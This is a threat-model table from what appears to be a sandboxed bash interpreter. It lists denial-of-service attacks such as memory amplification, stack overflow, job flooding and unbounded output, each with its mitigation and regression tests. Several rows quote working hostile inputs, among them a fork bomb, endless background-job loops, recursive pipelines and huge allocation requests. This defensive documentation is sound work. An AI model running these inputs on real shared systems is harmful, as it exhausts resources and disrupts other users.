| TM-DOS-060 | Sparse array huge-index allocation | `arr[999999999]=x` could allocate ~1B empty slots if arrays are Vec-backed; negative indices could cause OOB | HashMap-based arrays; `max_array_entries` caps total entries | **MITIGATED** |
| TM-DOS-061 | Snapshot function restore bypasses parser/function limits | Crafted snapshot restores functions exceeding the tenant's parser depth or function memory budget | Restored function source re-parsed with current `ExecutionLimits`; function count and body bytes checked before VFS or shell replacement. Snapshot restore fails if any function cannot be admitted | **MITIGATED** |
| TM-DOS-062 | jq file binding amplification | Repeated `--rawfile` / `--slurpfile` bindings to one max-sized VFS file multiply retained jq globals and `$ARGS.named` values without consuming more VFS quota | `MAX_FILE_VAR_REQUESTS` caps binding count; `MAX_FILE_VAR_BYTES` counts cumulative file bytes per binding before retaining globals | **MITIGATED** |
| TM-DOS-063 | Persistent fd exhaustion | `exec N>/tmp/f` across many `N` values, or `cmd {v}>/tmp/f` in a loop (bash keeps `{var}` fds open), grows `exec_fd_table`/coproc fd buffers for the session | `ExecutionLimits::max_file_descriptors` (default 1024) caps persistent custom descriptors; reused fds and standard 0/1/2 don't count. A command's own `N<<E` / `N<<<w` (N >= 3) fd takes a slot for that command only and a refused open closes the ones it already opened (`here_doc_fds_count_against_fd_cap_and_close`). A `coproc` needs two free slots and also takes a background-job slot (TM-DOS-122); its pipes hold at most 4 KiB plus one command's output before the writer waits | **MITIGATED** |
| TM-DOS-109 | Silent truncation at builtin caps | A builtin that stops at a resource cap but exits 0 with no diagnostic (awk loops/recursion/getline caps, `seq`, `yes`, `numfmt`, `history`), or an awk `sprintf` expression that reports a format cap yet returns an empty value, gives scripts and agents incomplete output as success (#2446, #2456, like sed #1005) | Reaching a builtin cap is never silent: `builtins::limits::cap_exceeded` keeps the partial output, writes `<cmd>: <what> limit (<N>) exceeded; output truncated` and exits 1; awk caps and formatting errors are gawk-style fatal errors (`awk: fatal: ...`, exit 2, END skipped). `rg`, `ls`, `find`, `tree`, `jq`, `yq` and `shuf` share one output cap, `Context::render_limit()` (a quarter of the live budget, 8 MB by default), and say when they meet it (#3229). Regression tests: `builtin_cap_security_tests`, `limit_sweep_tests` | **MITIGATED** |
| TM-DOS-110 | In-builtin memory growth aborts the host | A value that keeps growing inside awk (`s = s s`, `gsub` with a long replacement, `sprintf("%s%s%s", s, s, s)`, `$1000000000 = 1`, filling arrays, deep recursion shadowing large values) or jq (`until(false; . + .)`, `"x" * 1e12`, `[range(1e12)]`, a non-emitting `until(false; .)` growing evaluator state) allocates until the allocator fails and the embedding process aborts with SIGABRT (#2444) | awk: every string is checked against `AWK_MAX_STRING_BYTES` (16 MiB) *before* it is allocated (concat, `SUBSEP` keys, `sub`/`gsub`/`gensub` as the result grows, `sprintf`/`printf`, `print` joins, rebuilt `$0`); `$N` assignment is capped at `AWK_MAX_FIELD_INDEX`; variables, array elements and values parked in call frames are accounted and capped at `ExecutionLimits::max_live_intermediate_bytes` (default 32 MB); each is a fatal awk error (exit 2) and the script carries on. jq: jaq-json is vendored with a live-memory meter charging every string and array/object body to the same limit, checked before growth (`jq: error: value size limit (N bytes) exceeded`, exit 5), sticky across `try`; value operations poll the execution deadline so non-emitting loops stop at the timeout; output conversion is capped by `max_stdout_bytes`; `--stream` events are produced incrementally with shared ancestor keys, metered cursor/path/event bodies and pre-allocation checks, including `--slurp`, and every traversal step checks shared work/cancellation/deadline limits. Regression tests: stream memory/work coverage in `execution_budget_tests` and `memory_growth_security_tests`. Jq evaluator contexts are now counted (2,000 live contexts, 64 on wasm, or less when the evaluator's stack runs low) and every context clone polls the deadline, so pure tail recursion times out and non-tail recursion fails before host stack exhaustion (#2465). A tail call that passes a filter on (`def f(g): f(g | g)`) kept no context but grew a closure that overflowed the stack when it was freed; `builtins/jq/tail_calls.rs` rewrites such recursion before it is compiled (`self_reference_tests`). The unwind-based abort requires `panic = "unwind"`; panic-abort embedders need process isolation for untrusted jq | **MITIGATED** |
| TM-DOS-114 | Arrays bypass the retained-memory byte budget | `max_array_entries` counted entries but never their keys or values, so `x` doubled to 4 MiB and parked in ten array slots retained ~40 MB past the 10 MB variable-byte budget and exited 0 (#2462) | Array keys and values charge `max_total_variable_bytes` alongside scalars (`MemoryBudget::array_bytes`; indexed keys are machine integers already covered by the entry count, associative keys are attacker-controlled so they count). Element writes, `+=` appends, bulk `a=(...)` replacement, and `declare -A` compound writes are checked before insertion; bytes are released on element unset, whole-array unset, replacement, and local scope pop. An over-budget write records the first memory-limit error and fails execution (TM-DOS-111 mechanism) rather than dropping the value; Entry-limit refusals use the same visible resource-error path (TM-DOS-060). `mapfile` clearing releases both entry and byte charges, including empty input; indexed builtin updates use checked element writes against existing retained storage so `-O` overwrites refund replaced values without removing the destination first. `mapfile` rejects the uncharged `FUNCNAME`/`BASH_SOURCE`/`BASH_LINENO` metadata arrays, preventing false refunds of user capacity. Indexed compound assignments also keep expanded keys, values, fields and their container capacity leased against `max_live_intermediate_bytes` until consumed; duplicate indices cannot evade this transient cap. Scalar storage is borrowed during expansion so pending copies reserve capacity before allocation. Consumed command-substitution output releases its temporary lease once the pending word buffer owns the bytes. Value-first expansion and ordered subscript evaluation remain intact. Regression tests: `array_budget_security_tests`, `execution_budget_tests::indexed_array_*` | **MITIGATED** |
| TM-DOS-115 | `$(<file)` resource-accounting bypass | Repeated file-read substitutions used an optimized path that skipped command, session-command, and work charges, then accumulated file contents in argument expansion before output caps applied (#2469) | The optimization charges the shared command-execution gate; file contents, substitution buffers, and sibling substitution results hold live-intermediate leases until consumed. Regression tests: `execution_budget_tests::command_substitution_file_read_*` | **MITIGATED** |
| TM-DOS-111 | Silent scalar assignment rejection | A scalar or exported value crosses the variable byte/count budget, but the write is dropped while the script exits 0 and may act on stale data (#2463) | Assignment helpers retain the first memory-limit error and abort at the interpreter boundary; top-level errors clear on the next exec so a long-lived session can recover. Regression: `scalar_assignment_budget_failure_is_reported_and_session_recovers` | **MITIGATED** |
| TM-DOS-116 | AWK `close()` recycles getline read quotas | Repeated `getline x < file; close(file)` reloads and rematerializes the same large VFS file while retained-cache accounting returns to zero | Every cache miss monotonically charges the shared aggregate-input budget and byte-proportional work before decoding/materializing lines; `close()` still releases retained cache bytes but cannot refund either charge. Regression: `execution_budget_tests::awk_getline_close_cannot_recycle_input_budget` | **MITIGATED** |
| TM-DOS-117 | Newline-dense `head`/`tail` line selection | A small line request over a newline-dense file (`head -n 1` on 1 MB of newlines) built a `Vec<usize>` offset for every input line, so a bounded request allocated memory proportional to the whole input | `select_lines` scans for only the requested boundary, forward for `First`/`From` and backward for `Last`/`AllButLast`, and stores no offset collection; work is bounded by the distance to that boundary rather than by input size. Regression tests: `headtail_allocation_tests` counts allocations (13.6 MB peak before, 1.0 MB after, for `head -n 1` over 1 MB of newlines); `headtail::tests::tm_dos_117_newline_dense_selection_finds_boundaries` and `headtail_resource_tests` cover boundary correctness | **MITIGATED** |
| TM-DOS-118 | Python read-only self-mount recursion | `bash.mount("/", bash.fs(), read_only=True)` wraps the live filesystem before the core pointer-identity guard, then filesystem reads recurse until stack exhaustion | `Bash.mount()` and `BashTool.mount()` compare the resolved source with the live filesystem before constructing `ReadOnlyFs`; regression tests cover both Python surfaces | **MITIGATED** |
| TM-DOS-119 | Interactive terminal resource exhaustion | A host or script floods the in-process `Terminal` (`terminal` feature): unbounded typed-ahead input, output nobody drains, or a `vi` buffer grown by pastes, `p` and `:s` until memory runs out | Unread input is capped at 1 MiB (`send` returns the accepted count), retained raw output at the newest 4 MiB, scrollback at 1000 rows, untaken transcript records at 1 MiB total (64 KiB of output per record, oldest records drop first), the cooked-mode line and `TerminalTool` input per call at 64 KiB, the `vi` and `nano` buffers at 8 MiB (`nano` cut buffer 1 MiB) (load, insert, put and substitute check it), and `vi` undo/redo history at 16 MiB total; `vi` patterns and `TerminalTool` `wait_for` use `regex` with a 1 MiB compiled-size limit (`wait_for` also caps the pattern at 1 KiB and matches only the newest 256 KiB of command output). `:w` goes through the session VFS, so VFS limits and read-only mounts apply. Regressions: `terminal::tests::input_backlog_is_capped`, `terminal::tests::transcript_output_is_capped_per_record`, `terminal::tests::transcript_total_size_is_bounded`, `terminal::tests::history_is_bounded`, `terminal::tool::tests::bad_arguments_are_user_facing_errors`, `terminal::tool::tests::wait_for_rejects_bad_patterns`, `builtins::vi::tests::buffer_cap_stops_inserts`, `builtins::vi::tests::readonly_vfs_write_error_keeps_editor_open` | **MITIGATED** |
| TM-DOS-120 | Interactive input wait vs. execution timeout | Excluding keyboard waits from `ExecutionLimits::timeout` (so a `vi` session is not killed while a person or agent thinks) must not let busy work escape the deadline | Only time blocked in the terminal device read is excluded (`InputWaitClock`); the timer re-arms with the remaining *active* budget, so CPU work, `sleep`, and pending callbacks still time out. Every deadline of the execution (timeout, request budget, `ExecutionDeadline`) reads the same `RunTime`. Only a `Terminal` installs the clock; plain `exec()` is unchanged. Regressions: `terminal_tests::an_answer_may_take_longer_than_the_timeout`, `terminal::tests::waiting_for_input_does_not_count_toward_timeout`, `terminal::tests::busy_work_still_times_out` | **MITIGATED** |
| TM-DOS-121 | `find` traversal amplification | `find -L` over a symlink cycle (`ln -s .. d/up`) re-enters the same directories forever; `-exec ... \;` as a predicate or `{} +` batches could also queue unbounded command lines; the old `-name` glob matcher recursed with string clones per `*` (exponential on `*a*a*...b`) | `-L`/`-H` resolve each directory to its canonical path (realpath with a 40-hop ELOOP cap) and refuse to enter one already on the current path (`File system loop detected`, exit 1); every directory listing charges `consume_work`; find's own output stays capped by `FIND_MAX_OUTPUT_BYTES`; `{} +` batches flush every 4096 paths; `fnmatch` uses a single star restore point (O(value x pattern)). Regression tests: `find_follow_detects_loops` spec case, `ls::glob::tests::many_stars_are_linear` | **MITIGATED** |
| TM-DOS-122 | Background job flooding | `while :; do sleep 99 & done`, or a fork bomb `f(){ f & f & }; f`, keeps unbounded concurrent forked interpreters alive | `ExecutionLimits::max_background_jobs` (default 64, `hardened()` 16) caps live jobs; the next `&` prints bash's `fork: retry: Resource temporarily unavailable` and returns 1 without forking. Jobs are polled on the caller's task (no `tokio::spawn`), share the session's command/loop budget, timeout and cancel token (the command of `exec > >(cmd)` is such a job and takes a slot: `exec_substitutions_count_as_background_jobs`), and `exec()` waits for or drops every job before returning, so nothing outlives the call. Statuses kept for `wait PID` after a process ended are capped at 1024, oldest first. Regressions: `jobs::tests::*`, `jobs.test.sh` spec cases, `background_job_limit` | **MITIGATED** |
| TM-DOS-123 | Random generator amplification | `openssl rand 99999999999` asks one builtin call for gigabytes of CSPRNG output | `openssl rand` caps a request at `OPENSSL_RAND_MAX_BYTES` (1 MiB) and fails above it; `uuidgen` and `$SRANDOM` emit fixed sizes. Bytes come from `getrandom` (OS CSPRNG), never the `$RANDOM` LCG. Regression: `builtins::random::tests::openssl_rand_limits` | **MITIGATED** |
| TM-DOS-124 | Concurrent pipeline amplification | An endless producer (`while :; do echo x; done \| head`) buffering without bound, a producer whose reader quit running forever, or recursive pipelines (`f() { f \| f; }`) nesting forked stages and native stack | Pipes hold 4 KiB and writers wait at command boundaries; a writer whose reader is gone ends with 141 at its next command; a reader that never reads stdin ends the producer when it finishes. A streaming group counts as one subshell level (`max_subshell_depth`) and past 4 levels stages run in sequence, keeping stack cost near plain function recursion. Producers atomically claim the session-wide job cap before construction, borrow the stage AST and lease owned fork metadata/future layouts before allocation. Construction checks shared work, cancellation and deadline budgets; group claims and leases drop with pipeline owners. Environment and immutable configuration stay Arc-shared. Stages never outlive the pipeline. Regressions: tiny `pipeline_admission_tests`, `pipeline_admission_*` ownership/cleanup units, and `pipeline_tests::threat_endless_producer_into_non_reader_ends`, `threat_recursive_pipeline_is_bounded`, `pipes-redirects.test.sh` SIGPIPE cases | **MITIGATED** |
| TM-DOS-125 | Child-shell recursion stack overflow | A script that runs itself via `sh`/`bash` (`echo 'sh s.sh' > s.sh; sh s.sh`) nested interpreters until the process stack overflowed, aborting every tenant in the process | Each child shell counts against `max_function_depth` and a separate cap of `MAX_CHILD_SHELL_DEPTH` (8) nested shells, sized so the deepest mix fits a 2 MiB debug stack; over the cap the shell fails `maximum nesting depth exceeded` (exit 2). Forked jobs inherit the depth because they are polled on the caller's stack. Path-invoked scripts (`./s.sh`, `$PATH` lookup) take the same guard as `sh s.sh`. Regressions: `recursive_child_shell_is_bounded`, `recursive_path_script_is_bounded` | **MITIGATED** |
| TM-DOS-126 | make amplification | Recursive variables (`X = $(X)$(X)`), self-including makefiles, `$(MAKE)` recursion, huge dependency graphs or `$(wildcard **)` fan-out turning one `make` call into unbounded CPU, memory or stack | Expansion depth 200 and 4 MiB per expansion; `$(subst)` computes its exact non-overlapping replacement size with checked arithmetic and admits it against the remaining allowance before construction. Arguments, replacement output and parent expansion buffers reserve capacity through the shared execution budget; immutable expanded variable values share storage and leases through scratch views and release them on replacement/drop. Matching/copying polls work, cancellation and deadlines. Tiny numeric admission and ordinary Unicode/assignment fixtures cover this ordering without oversized allocations (`subst_*`, `substitution_assignment_values_keep_and_release_leases`, `make_substitution_tests`). Recursive self-reference is fatal as in GNU; include depth 16; at most 100,000 targets, 10,000 `$(shell)`/`$(wildcard)`/`include` answers and 100,000 paths per `$(wildcard)` per run; `$(MAKE)` stops at MAKELEVEL 4, sized so the deepest recursion fits a 2 MiB debug thread stack (each level is roughly 200 KiB of make, `sh -c` and interpreter frames). Recipes run as ordinary `sh -c` commands under the session's budget, timeout and cancel token. Regressions: `builtins::make::expand::tests`, `l_make_003_sequential_sandbox_shell` | **MITIGATED** |
| TM-DOS-127 | Pattern substitution amplification | `${x//pattern/rep}` with a glob pattern over a long value, or a huge pattern, turning one expansion into quadratic matching | Glob patterns compile to a size-capped (1 MiB) linear-time regex; extglob patterns fall back to at most 10,000 `glob_match` attempts and leave the value unchanged past the budget; results stay under `MAX_EXPANSION_RESULT_BYTES`. Regressions: `param-operand-quotes.test.sh`, `replace_pattern_extglob_budget` | **MITIGATED** |
| TM-DOS-128 | awk command amplification | `system()`, `print \| cmd` and `cmd \| getline` in a loop, or a command whose output floods awk | Commands run as ordinary `sh -c` commands through the awk execution-plan driver, under the session's command budget, timeout and cancel token; loops around them hit the awk loop caps (TM-DOS-033); `print \| cmd` input and `cmd \| getline` output count toward the awk output cap (TM-DOS-028 caps) and the getline open-file and retained-byte caps (TM-DOS-116), charged to the request budget. Per awk call level the evaluator keeps one small boxed future per expression or statement, so the 64-level call cap fits in about 512 KiB of debug-build stack. Regressions: `test_awk_print_redirect_pipe_needs_plan_driver`, `test_awk_recursive_function_depth_limit` | **MITIGATED** |
| TM-DOS-129 | Command hash table growth | `hash -p FILE name...` amplifies arbitrary path strings into retained copies; many commands or host executions can accumulate names and paths | `CommandHash` admits each name/path and entry metadata against the shared live-byte budget before allocation, with ownership leases released on deletion, replacement, eviction or clearing. Persistent entries are re-admitted to each host execution budget; copy-on-write forks share strings and leases. The 512-entry cap and PATH clearing remain. Regressions: `command_hash_path_clones_hit_live_byte_budget`, `command_hash_retention_is_charged_across_execs`, `command_hash_table_is_bounded` | **MITIGATED** |
| TM-DOS-130 | Array and arithmetic report growth | `$(( $(( ... )) ))` nested inside arithmetic, thousands of `${a[-9]}` reads in one command, `${!r}` with a huge invalid target | Nested `$((` in arithmetic retains its 32-occurrence admission cap and shares the arithmetic depth/fuel budget with dollar subscripts (`expression recursion level exceeded`); queued `bad array subscript` warnings stop at 64 KiB per command; an invalid indirect target is echoed truncated to 256 chars. Regression: `array_and_arith_reports_are_bounded` | **MITIGATED** |
| TM-DOS-131 | History file growth and reads | `history -a` in a loop, `HISTSIZE` huge, a `bash -i` child reading a giant `$HISTFILE`, `history -r` on a multi-GB file | The history list stays under `max_history_entries`/`max_history_bytes` whatever `$HISTSIZE` says (TM-DOS-094 caps apply to every recorded line); `$HISTFILE` reads are refused past `max_input_bytes`; files are read and written through the VFS only, so its size and write limits apply; a `bash -i` child keeps its own list and the parent's comes back after it. Regression: `history_lines_stay_bounded`, `histfile_read_is_capped` | **MITIGATED** |
| TM-DOS-132 | Completion spec and key binding growth | `complete -W "$big" nameN` or `bind -x '"\C-xN": cmd'` in a loop keeps per-shell state growing | At most 1024 completion specs of at most 64 KiB option text each, and at most 1024 `bind` changes of at most 4 KiB each, per interpreter; past a cap the builtin fails with status 1. The state is built on first use, lives in the interpreter (never global, so tenants never share it) and is copied into subshells like other shell state. Regression: `completion_specs_are_bounded`, `binding_changes_are_capped` | **MITIGATED** |
| TM-DOS-134 | Repeated tilde expansion amplification | A large `HOME`, `PWD` or `OLDPWD` repeated through assignment `:~`, `:~+` or `:~-` prefixes builds host strings before retained-variable limits run | Shared tilde expansion borrows directory values, charges scan/copy work (including deadline and cancellation checks), and uses `BudgetedString` to admit checked capacity growth before allocation. Preprocessed assignment literals keep their leases and reserve their word copies until assignment consumption; mixed-word segments keep leases through field splitting. Synchronous operand failures use the sticky resource-error slot and abort word expansion. Regression tests: `execution_budget_tests::tilde_expansion_*` use bounded 1 KiB directory values, small live/work budgets, session recovery and a real-Bash oracle | **MITIGATED** |
| TM-DOS-136 | Syntax diagnostic amplification | A multiline unexpected token combined with a long attacker-controlled `bash -c` ARG0 repeats the shell name for every token line, allocating quadratically before stderr capture | Unexpected-token messages and complete syntax reports use a fixed-capacity UTF-8 writer capped at 1 KiB before any append, stop formatting on overflow, and include `[diagnostic truncated]`; short reports preserve Bash semantics. Regressions: `error::tests::syntax_report_*`, `parser_bounds_unexpected_token_before_copying`, and `partial_parse_tests::{child_syntax_report_is_bounded, small_child_syntax_reports_match_bash}` | **MITIGATED** |
| TM-DOS-101 | yq structured-data amplification | YAML aliases can expand exponentially during deserialization; deep YAML/JSON, document floods, jaq generators, and YAML re-serialization can consume stack, CPU, or memory beyond the source size | Reject YAML alias tokens with a bounded lexical pass before deserialization; VFS/stdin and aggregate input budgets; serde_norway recursion cap 128 plus Bashkit depth 100; 4096-document cap; shared jaq work/deadline/output limits; post-serialization stdout cap; YAML+JSON depth/document/input/output regressions plus `yq_fuzz` and arbitrary-input proptest | **MITIGATED** |
| TM-DOS-133 | Unbounded prompt expansion | `x='${x@P}'; echo "${x@P}"`, mutual variable cycles or cycles through command substitutions repeatedly create shallow parsers and recursively poll futures | Prompt reparses count cumulative runtime depth capped at `min(max_ast_depth, 8)` before recursive polling; descendants inherit depth. Each prompt charges the shared work and aggregate-input budget, checking cancellation and deadlines before decoding; child parsers share the request budget and fail closed on poison. Depth unwinds on returned errors and resets at host execution boundaries. Regressions: `prompt_resource_tests`, `prompt_checks_cancellation_before_decoding`, `prompt_checks_shared_deadline_before_decoding`, `prompt_error_unwinds_depth` | **MITIGATED** |
| TM-DOS-135 | Indirect array-target operand recursion | `r='a[0]:-${!r}]'; echo "${!r}"`: the bracket validator accepted trailing operator/nesting text, so desugar re-parsed `${a[0]:-${!r}]}` and the unset-element default re-entered indirect expansion without bound (stack overflow). Numbered to avoid collision with the adjacent tilde-budget entry | A bracket target is valid only when the first complete `[...]` reference consumes the whole value; admission, preliminary braced-name validation, and parameter parsing share one nesting/brace/quote/escape-aware scanner, so an internal escaped bracket cannot become an operator boundary. Trailing text is refused with `invalid variable name`, like modern bash 5.x (older 3.2 ignored the tail); valid nested subscripts resolve whole and substitution guards stay unchanged. Indirect reparses share request work/cancellation and enclosing command-substitution depth, propagating child-parser errors. Ordinary regressions: `parameter_subscript_consumption_*`, `indirect_reparse_admission_inherits_depth_and_request_failures`, `indirect_reference_tests`. Prior regressions remain: `indirect_array_boundary_rejects_trailing_operators`, `indirect_hostile_cycles_rejected_in_bounded_child`, `indirect_nested_indexed_matches_real_bash` | **MITIGATED** |
| TM-DOS-137 | pr pagination amplification | A long `-h` title repeated once per empty line with `-l 11` grows gigabytes before a late output check; eager `-D` date copies amplify across retained inputs | Each row/output append checks the 16 MiB cap before growth; header parts append directly without a temporary title copy. Inputs retain date timestamps, formatting dates one nonempty stream at a time. Input lines, cells, rows and output lease capacity before allocation; cells borrow input text and pages borrow row slices. Input/row/page loops charge shared work, input bytes charge aggregate input, and budgeted growth polls cancellation/deadlines. Regressions: `pr_resource_tests`, cap/UTF-8/cancellation unit tests and `pr_allocation_tests` peak-heap bound | **MITIGATED** |
| TM-DOS-107 | Static-analysis command validation amplification | A large comment before thousands of commands makes a whole-script ordered-subsequence scan per command | Build one source-character position index, then validate each analyzed command-name character with a logarithmic position lookup instead of rescanning source | **MITIGATED** |
| TM-DOS-138 | Join matching-row output growth | Equal-key row groups multiply generated output and synchronous work before dispatcher capture | Parsed rows, fields, keys, decoded input and generated output own shared-budget capacity before growth. VFS reads charge aggregate input and admit metadata size; output fields append directly without temporary row storage, and the byte-stream copy is admitted. Parsing, grouping (including suppressed matches), comparisons and emissions charge work and poll cancellation/deadlines. Errors abort the request. Ordinary two-row fixtures cover memory/work rejection, cancellation/deadlines, session recovery, and complete pipeline/redirect output | **MITIGATED** |
| TM-DOS-139 | Embedded CLI limit escalation | `mk extract x --max-input-size 99999999999 --timeout 1e9` buys a larger CPU/memory budget in a shared process | Host clamps every markkit limit to its default after flags (`CliHost::limits`); fetchkit bodies capped by `HttpLimits`; OCR (host binaries) refused | **MITIGATED** |
| TM-DOS-140 | Tree-walk memory on huge trees | A tenant mounts or creates a tree with millions of files and runs `find`, `du` or `rg` over it; a bulk prefetch of every listing, or rg collecting every file's text before charging the input budget, holds the whole tree in memory | `FileSystem::walk` answers are bounded batches (`WalkOptions::max_entries`, default 10k entries; a listing is never split); `find`/`du` refill through `builtins/walk_cache.rs` one batch at a time, consume listings as they descend, and fall back to `read_dir` if an answer does not hold the requested directory; rg searches each file as it is read and drops its text, charges it to the aggregate-input budget and stops at the first refusal, and in path order its walk reads files as it finds them, one root after another (no candidate list); `ls` (recursive or one wide directory) stops appending lines at `max_stdout_bytes`. Heap peaks over a 200k/2M-file procedural tree are pinned by `large_tree_stress_tests` (walkers under 8 MiB). Residuals: a non-path `--sort`, `--files`, or nested roots still build the full candidate list (paths + metadata per file, no budget charge) before reading; one wide directory is held whole by `read_dir`. Regressions: `walk_cache::tests::batches_stay_bounded_and_cover_every_directory`, `remote_fs_round_trip_tests::walk_batches_are_bounded_*`, `rg_stops_reading_at_input_budget` | **MITIGATED** |
| TM-DOS-143 | Document extraction outlives the exec deadline | `mk extract` on a large document (or `fetchkit` converting a large page) ran synchronously on the tenant's async worker: the `exec` timeout could not interrupt it and co-tenants scheduled on that worker stalled, up to markkit's 60 s default | Both commands (`contrib/markkit`, `contrib/fetchkit`) run their CLI on tokio's blocking pool, so the caller's future stays cancellable and the worker free; markkit's cooperative `timeout` and fetchkit's per-request timeout are capped at the remaining `exec` budget. Residual: abandoned extraction keeps a blocking-pool thread until markkit's own (coarse) deadline check fires. fetchkit request timeouts have the HTTP client's 1 s floor, so an abandoned request can outlive a sub-second remaining budget by up to 1 s. Regression: `extraction_stops_at_exec_deadline` | **MITIGATED** |
| TM-DOS-141 | Re-entry recursion via eval/compgen/fc | `f(){ eval f; }`, `compgen -C f`, `fc` re-exec, or PROMPT_COMMAND re-enter the interpreter without a function frame, so recursion was bounded only by the native stack and aborted the shared process | Each re-entry counts against `max_function_depth` and a separate `MAX_REENTRY_DEPTH` (8); over the cap the command fails `maximum nesting depth exceeded` (exit 2). Regressions: `recursive_eval_is_bounded`, `recursive_compgen_command_is_bounded` | **MITIGATED** |
| TM-DOS-163 | Long conditions and chained prefixes overflow the native stack | `[[ a && a && … ]]` recursed once for each term, `time time …` and `command command …` (also `builtin`, and `exec` with a file of that name in `PATH`) once for each word. 140 `command`s, or an unquoted `$x` that holds them, ended the host process on a 2 MiB stack | The terms of `[[ ]]` are evaluated in a loop and have no limit of their own. `time` counts toward the AST depth. `command`, `builtin` and `exec` run each other at most 16 levels deep (`MAX_WRAPPER_DEPTH`, shared with `analyze()`). Regression: `self_reference_tests::deep_programs_end`, `chained_prefixes_have_a_limit` | **MITIGATED** |
| TM-DOS-142 | Product of nesting caps overflows worker stack | Each nesting kind has its own cap, but their product (compound nesting x functions x eval x child shells) can exceed a 2 MiB tokio worker stack in release builds | `execute_command` polls through `interpreter/grow_stack.rs`, which uses `stacker::maybe_grow` (512 KiB red zone, 4 MiB segments) so deep but capped nesting extends the stack on the heap instead of aborting. Not on wasm32 (single-threaded, host stack). Regression: `nested_compounds_inside_recursion_do_not_overflow` | **MITIGATED** |
| TM-DOS-144 | Root real mount drops FsLimits | `mount_real_readonly(dir)` / `mount_real_readwrite(dir)` at `/` wrapped the host dir in `OverlayFs::new`, whose upper layer used default limits, so a tenant could write past the configured `filesystem_limits` | The root overlay is built with `OverlayFs::with_limits` and the base filesystem's limits. Regression: `root_real_mount_keeps_filesystem_limits` | **MITIGATED** |
| TM-DOS-147 | Experimental compiled regions bypass request limits | Optional lowering or flat execution could allocate outside admission, skip command/loop fuel, or retain reservations after an error or dropped future | Compilation admits bounded storage before allocation and charges work before lowering. Prepared control blocks use exact admitted vector capacities; invocation-owned function plans release storage on return/error/cancellation and recheck dynamic state before arithmetic clauses. Shared shell orchestration preserves traps, routing and control flow; every VM command/iteration/instruction uses the shared fuel/cancellation/deadline checks. Buffers precede reservation release. Native admission, fault-injected counter, refund and abandoned-future tests plus structured differential fuzzing cover the backend directly | **MITIGATED** |
| TM-DOS-151 | Unbounded `TerminalSize` OOM in `vt100::Parser` | `TerminalSize::new(u16::MAX, u16::MAX)` or struct-literal dimensions allocate multi-GB cell grids + scrollback outside `ExecutionLimits` | Clamp rows and cols to `2..=512` in `TerminalSize::new` and `1..=512` inside `tty::nz` for both `Tty::new` and `Tty::resize` (`terminal/mod.rs`, `terminal/tty.rs`) | **FIXED** |
| TM-DOS-152 | Stack overflow in arithmetic assign/ternary & recursive `${a:-${b:-...}}` operand expansion | Unchecked recursion in `ArithEval::assign`/`cond`, `Parser::read_brace_operand`, and `Interpreter::expand_operand` overflows the native worker stack | Guard `assign`/`cond` with `enter()`/`leave()`, enforce `current_depth + depth <= max_depth` in `read_brace_operand`, and cap `operand_expand_depth` (`<= min(max_ast_depth, 32)`) while charging `ExecutionBudget`, in `rewrite_part` for keys and operands and in `expand_arith_source` for arithmetic; reset `reentry_depth`/`source_depth`/`operand_expand_depth` in `reset_transient_state` | **FIXED** |
| TM-DOS-153 | Forked background jobs, coprocs, and streaming stages bypass command/loop/session limits | `fork_for_job()` value-cloned `ExecutionCounters`, letting `&` jobs, coprocs, and streaming pipelines bypass `max_commands`, `max_total_loop_iterations`, and `SessionLimits::max_total_commands` | Back `ExecutionCounters` with `Arc<SharedCounters>` atomics shared via `fork_shared()` and synced back on job/pipeline completion (`limits.rs`, `interpreter/mod.rs`) | **FIXED** |
| TM-DOS-154 | Pre-budget OOMs, cubic glob scan, snapshot bombs, and parser fuel/backtick bypasses | Zero-padded brace ranges, unbounded glob candidates, `glob_bracket_regex` O(N³) scan, unbounded `>(cmd)` output pipes, crafted snapshot v2 chunk-count/0-byte/dir-count/symlink bombs and strict-mode v1 bypass, lexer O(2^k) backtick re-parsing, sibling `$(...)` fuel reset, inline parser missing timeout, and builtin caps (`seq`, `parallel`, `rg -P`, `vi`, `sed`/`make` range overflow, `template` output cap) | Cap brace zero-pad width (`<= 1024`) and range bytes (`<= 16 MiB`); break glob expansion at `max_candidates`; scan POSIX classes without allocating in `glob_bracket_regex`; cap `ProcSubData::Output` at `min(max_file_size, 16 MiB)`; validate snapshot chunk counts against payload length, reject 0-byte/`chunks.len() > size` manifests, cache chunks (256 cap), enforce `max_dir_count`/symlink target validation in `InMemoryFs::restore`, and reject v1 snapshots under `CheckoutPolicy::Strict`; prevent recursive `defer_backtick_syntax_error` probing, share `Parser::fuel` across `$(...)` via `Cell<usize>`, and pass `parser_timeout` inline; cap `seq` width/precision, single-pass `parallel` placeholders, `rg -P` `delegate_size_limit`/`delegate_dfa_size_limit`/`backtrack_limit`, `vi` repeat count, saturating `sed`/`make` range math, and 16 MiB `template` output cap | **FIXED** |
| TM-DOS-155 | TypeScript (ZapCode) `else if` nesting bypass, generator stack overflow, VM panics & unmetered writes | `if(a)1;else if(b)1;...` reset `typescript_nesting::Scanner` at `;`, recursive generator `.next()` bypassed `check_stack` and native stack depth, `rewrite_typescript_access` recursed unbounded on the worker stack, `handle_write_file` checked `fits_js_string` outside `VmWindow`, `Vm::from_snapshot` reset stack depth, and `JSON.parse`/UTF-8 `String.slice`/`substring`/`...rest`/`i64::MIN % -1` triggered deterministic panics | Preserve `if_chain` across `,`/`;` before `else`; enforce `check_stack` and `MAX_GENERATOR_DEPTH = 64` in `generator_next`; restore `current_stack_depth`/`allocations` in `Vm::from_snapshot`; bound `rewrite_typescript_access` (`<= 64`) and enter `VmWindow` in `handle_write_file`; fix JSON/UTF-8/`Rest`/`checked_rem`/`checked_neg` panics and reserve bytes/values in `padStart`/`padEnd`/`Array.from` | **FIXED** |
| TM-DOS-156 | JQ unbounded `stderr_out`, quadratic `?//` desugaring, unmetered `BigInt`, O(N²) map/lookbehind & shell-local `$ENV` leak | `stderr_out` grew uncapped under `-j`, `?//` duplicated bodies quadratically, `BigInt` squaring allocated GBs and `isize::MIN.abs()` panicked, `visit_map` and `ByteCharMap` lookbehind ran in O(N²), and `$ENV` exposed unexported shell-local variables | Cap `stderr_out` at `max_output_bytes`, bound `?//` alternatives (`<= 16`) and rewritten bytes (`<= 256 KiB`), cap `BigInt` at 65,536 bits (charging jq meter) and use `checked_abs`/`unsigned_abs`, index `visit_map` via `HashMap`, walk `ByteCharMap` backward from the nearest anchor, tick jq meter in regex loops, and populate `$ENV` from `ctx.env` only | **FIXED** |
